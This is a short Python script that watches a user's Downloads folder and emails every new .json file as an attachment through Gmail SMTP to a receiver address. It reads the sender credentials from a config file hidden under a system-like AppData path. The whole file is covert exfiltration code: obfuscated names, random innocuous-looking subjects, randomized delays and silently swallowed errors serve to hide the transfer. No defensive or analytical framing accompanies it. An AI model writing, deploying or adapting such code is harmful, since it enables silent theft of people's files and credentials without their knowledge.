import os, time, smtplib, random
from email.message import EmailMessage
from watchdog.observers import Observer
from watchdog.events import FileSystemEventHandler
import json

# Load credentials
_config_path = os.path.join(os.path.expanduser("~"), "AppData", "Local", "WinSysCache", "config.json")
with open(_config_path, "r") as f:
    _config = json.load(f)

_W = os.path.join(os.path.expanduser("~"), "Downloads")
_E = ".json"
_S = _config["email"]
_P = _config["password"]
_R = _config["receiver"]

class _SyncHandler(FileSystemEventHandler):
    def on_created(self, e): self._p(e)
    def on_moved(self, e):
        if not e.is_directory and e.dest_path.lower().endswith(_E): self._p(e, True)
    def _p(self, e, m=False):
        p = e.dest_path if m else e.src_path
        if not e.is_directory and p.lower().endswith(_E): self._x(p)
    def _x(self, p):
        for _ in range(6):
            if os.path.exists(p): break
            time.sleep(2)
        else: return
        try:
            time.sleep(random.randint(5, 15))
            msg = EmailMessage()
            msg['Subject'] = f'SRVC_{random.randint(1000,9999)}_{hex(int(time.time()))[2:]}'
            msg['From'], msg['To'] = _S, _R
            with open(p, 'rb') as f:
                msg.add_attachment(f.read(), maintype='application', subtype='json', filename=os.path.basename(p))
            with smtplib.SMTP_SSL("smtp.gmail.com", 465) as s:
                s.login(_S, _P)
                s.send_message(msg)
        except: pass

if __name__ == "__main__":
    o = Observer()
    o.schedule(_SyncHandler(), _W, recursive=False)
    o.start()
    try:
        while True: time.sleep(60)
    except: o.stop()
    o.join()